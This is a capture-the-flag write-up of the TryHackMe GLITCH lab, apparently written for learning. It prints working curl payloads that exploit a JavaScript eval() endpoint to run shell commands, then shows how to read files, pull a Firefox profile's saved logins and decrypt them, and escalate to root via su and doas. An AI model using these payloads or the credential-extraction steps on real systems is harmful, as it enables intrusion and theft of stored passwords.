# GLITCH — TryHackMe CTF write-up

**Author:** Hack Er  
**Challenge:** GLITCH  
**Target:** TryHackMe lab machine  
**Category:** Web exploitation and privilege escalation

## Summary

I solved GLITCH by finding an undocumented `/secret` route, identifying the cookie behavior, and then exploiting a command-injection-style JavaScript evaluation bug in `POST /api/items`.

The vulnerable endpoint evaluated the `cmd` query parameter with JavaScript `eval()`. The application ran as the Linux user `user`. I used that access to inspect the target, found the real `doas` configuration, and discovered that `v0id` was permitted to run commands as root. The password stored in the Firefox profile of `user` allowed me to authenticate as `v0id`. Finally, I used `doas` to read the root flag.

I left the exact flag out of this write-up:

```text
[FLAG REDACTED]
```

## Initial enumeration

The initial full-port scan showed the host as up, but all ports appeared filtered from the first environment. The web service was still reachable through the lab VPN, so I continued with HTTP enumeration instead of assuming that the scan result described the whole situation.

The main page was a minimal HTML document titled `not allowed`. Its JavaScript contained this function:

```javascript
function getAccess() {
  fetch('/api/access')
    .then((response) => response.json())
    .then((response) => {
      console.log(response);
    });
}
```

That gave me the first useful API path: `/api/access`.

I also created a small wordlist from the likely API and administrative paths. Most paths returned `404`, but `/secret` returned `200`.

```text
/admin      404
/login      404
/debug      404
/flag       404
/secret     200
/api        404
```

## The cookie behavior

A request to `/secret` without a cookie returned the normal page and set this cookie:

```http
Set-Cookie: token=value; Path=/
```

The response from `/api/access` contained the answer to the first question, **“What is your access token?”**:

```json
{"token":"[ACCESS TOKEN REDACTED]"}
```

I decoded the returned Base64 value locally:

```bash
printf '%s' '<BASE64 ACCESS TOKEN>' | base64 -d
```

The decoded value was the answer for Question 1. I am leaving the exact value out of this write-up.

The cookie issued by `/secret`, `token=value`, was separate from the access-token answer. That cookie allowed the interesting API behavior.

I kept the cookie in a curl cookie jar:

```bash
BASE=http://TARGET_IP
rm -f /tmp/glitch.cookies
curl -sS -c /tmp/glitch.cookies "$BASE/secret" >/dev/null
curl -i -sS -b /tmp/glitch.cookies "$BASE/api/access"
```

## Finding the vulnerable endpoint

A normal request to `/api/items` returned JSON data:

```json
{
  "sins": ["lust", "gluttony", "greed", "sloth", "wrath", "envy", "pride"],
  "errors": ["error", "error", "error", "error", "error", "error", "error", "error", "error"],
  "deaths": ["death"]
}
```

My first POST put `cmd` in the request body. That returned:

```json
{"message":"there_is_a_glitch_in_the_matrix"}
```

The clue was that the application expected `cmd` in the query string, not in the body. I retested with a harmless expression:

```bash
curl -i -sS -X POST \
  -b /tmp/glitch.cookies \
  --get --data-urlencode 'cmd=1+1' \
  "$BASE/api/items"
```

The response was:

```text
vulnerability_exploited 2
```

This confirmed arbitrary JavaScript evaluation.

## Confirming the execution context

I checked the current working directory:

```bash
curl -sS -X POST -b /tmp/glitch.cookies --get \
  --data-urlencode 'cmd=process.cwd()' \
  "$BASE/api/items"
```

The application returned:

```text
vulnerability_exploited /var/webroot
```

That path was stale or unavailable when accessed through `fs`, so I enumerated the real application directory and the home directories directly:

```javascript
(()=>{
  let fs=require('fs');
  let ps=['.','/var','/var/web','/var/webroot','/home','/home/user','/home/v0id','/tmp'];
  return ps.map(p=>{
    try { return p+' => '+fs.readdirSync(p).join(',') }
    catch(e) { return p+' => '+e.code }
  }).join('\n')
})()
```

The important results were:

```text
. => app.js,middleware,node_modules,package.json,public,routes
/var/web => app.js,middleware,node_modules,package.json,public,routes
/var/webroot => ENOENT
/home => user,v0id
/home/user => .bash_history,.bashrc,.cache,.firefox,.gnupg,.npm,.pm2,.ssh,user.txt
/home/v0id => .bash_history,.bashrc
```

I then confirmed the execution identity:

```bash
curl -sS -X POST -b /tmp/glitch.cookies --get \
  --data-urlencode 'cmd=require("child_process").execSync("id; whoami; hostname").toString()' \
  "$BASE/api/items"
```

The target returned:

```text
uid=1000(user) gid=1000(user) groups=1000(user),30(dip),46(plugdev)
user
ubuntu
```

The RCE was running as `user`.

## Reading the application source

The route source explained the vulnerability directly:

```javascript
router.post('/items', (req, res) => {
  if (req.query.cmd) res.send('vulnerability_exploited ' + eval(req.query.cmd));
  else res.status(400).json({ message: 'there_is_a_glitch_in_the_matrix' });
});
```

The complete route also showed that `/api/access` returned the Base64-encoded access token:

```javascript
router.get('/access', (req, res) => {
  res.json({ token: '<BASE64 ACCESS TOKEN>' });
});
```

The application was a small Express service under `/var/web`.

## Looking for privilege escalation

The first privilege escalation checks showed that `sudo` required a password. The SUID list contained an unusual binary:

```text
/usr/local/bin/doas
```

The default `/etc/doas.conf` did not exist. I searched the alternative configuration path and found:

```text
/usr/local/etc/doas.conf
```

I read it through the existing RCE:

```bash
curl -sS -X POST -b /tmp/glitch.cookies --get \
  --data-urlencode 'cmd=require("fs").readFileSync("/usr/local/etc/doas.conf","utf8")' \
  "$BASE/api/items"
```

The configuration was:

```text
permit v0id as root
```

This established the intended escalation chain:

```text
user -> v0id -> root
```

The `doas` binary could not be used directly from the `user` context because the configuration only permitted `v0id` to run commands as root.

## Finding the password in the Firefox profile

The Firefox profile of `user` contained the standard credential files:

```text
/home/user/.firefox/b5w4643p.default-release/key4.db
/home/user/.firefox/b5w4643p.default-release/cert9.db
/home/user/.firefox/b5w4643p.default-release/logins.json
```

The relevant login entry in `logins.json` was for:

```text
https://glitch.thm
```

The username and password fields were encrypted with Firefox NSS. I copied `key4.db`, `cert9.db`, and `logins.json` through the RCE using Base64, then reconstructed them locally.

The first decryption attempt failed with `NSS_Init failed`. The missing pieces were `cert9.db` and the `sql:` profile prefix. After adding both, I used the installed `libnss3` library and a small Python `ctypes` wrapper around `PK11SDR_Decrypt`.

The decrypted credential was used locally but is redacted here:

```text
Username: [REDACTED]
Password: [REDACTED]
```

## The TTY problem

The first attempt to run `su` through a normal `execSync` call failed:

```text
su: must be run from a terminal
```

That happened because the RCE process had no controlling TTY. I tried using `script`, but the command kept waiting for interactive input and eventually caused an Nginx `504 Gateway Time-out`.

There were several important mistakes in this part:

1. I initially ran `su` on my local terminal. The local environment did not have a `v0id` user. The command had to run on the target through the RCE.
2. I sent the password before the prompt appeared. `su` ignored it, so the test produced an authentication failure that was not conclusive.
3. The first pseudo-TTY script sent the same password repeatedly because it searched the whole output buffer for the word `Password`.
4. A Python file named `/tmp/pty.py` shadowed Python's standard `pty` module. This produced:

   ```text
   AttributeError: module 'pty' has no attribute 'fork'
   ```

   Renaming the file fixed the import collision.
5. The generated script contained a typo, `OSErrRor`, instead of `OSError`.
6. One payload had broken shell quoting and produced `curl: (3) URL using bad/illegal format or missing URL`.
7. One version of the script waited longer than the Node `execFileSync` timeout and caused `spawnSync python3 ETIMEDOUT`.

I fixed these issues by using a real pseudo-TTY, waiting for the password prompt, and responding once per prompt. The final output was:

```text
Password:
Password:
uid=0(root) gid=0(root) groups=0(root)
[ROOT FLAG REDACTED]
```

The two prompts came from the two authentication steps: entering `v0id` with `su`, then using `doas` as `v0id`.

## Final chain

The complete chain was:

```text
/secret
  -> token=value cookie
/api/access
  -> Question 1 access token
POST /api/items?cmd=1+1
  -> JavaScript eval RCE
RCE as user
  -> read /usr/local/etc/doas.conf
  -> permit v0id as root
Firefox profile
  -> decrypt the stored credential locally
su - v0id
  -> doas -u root
  -> read /root/root.txt
```

## Lessons from the solve

The most useful clue was not the Base64 token. It was the change in behavior between a POST body parameter and a query parameter. The `400` response from the body-based request showed that the route was checking `req.query.cmd`.

The target's error messages were also useful. They exposed the application path `/var/web/routes/api.js`, confirmed the use of `eval`, and showed the difference between the application's working directory and the real filesystem layout.

The main operational lesson was to keep each RCE command short. Long nested shell, JavaScript, and Python quoting created avoidable failures. Breaking the work into small steps made it easier to identify whether the problem was the target, the shell, the URL encoding, or the pseudo-TTY.
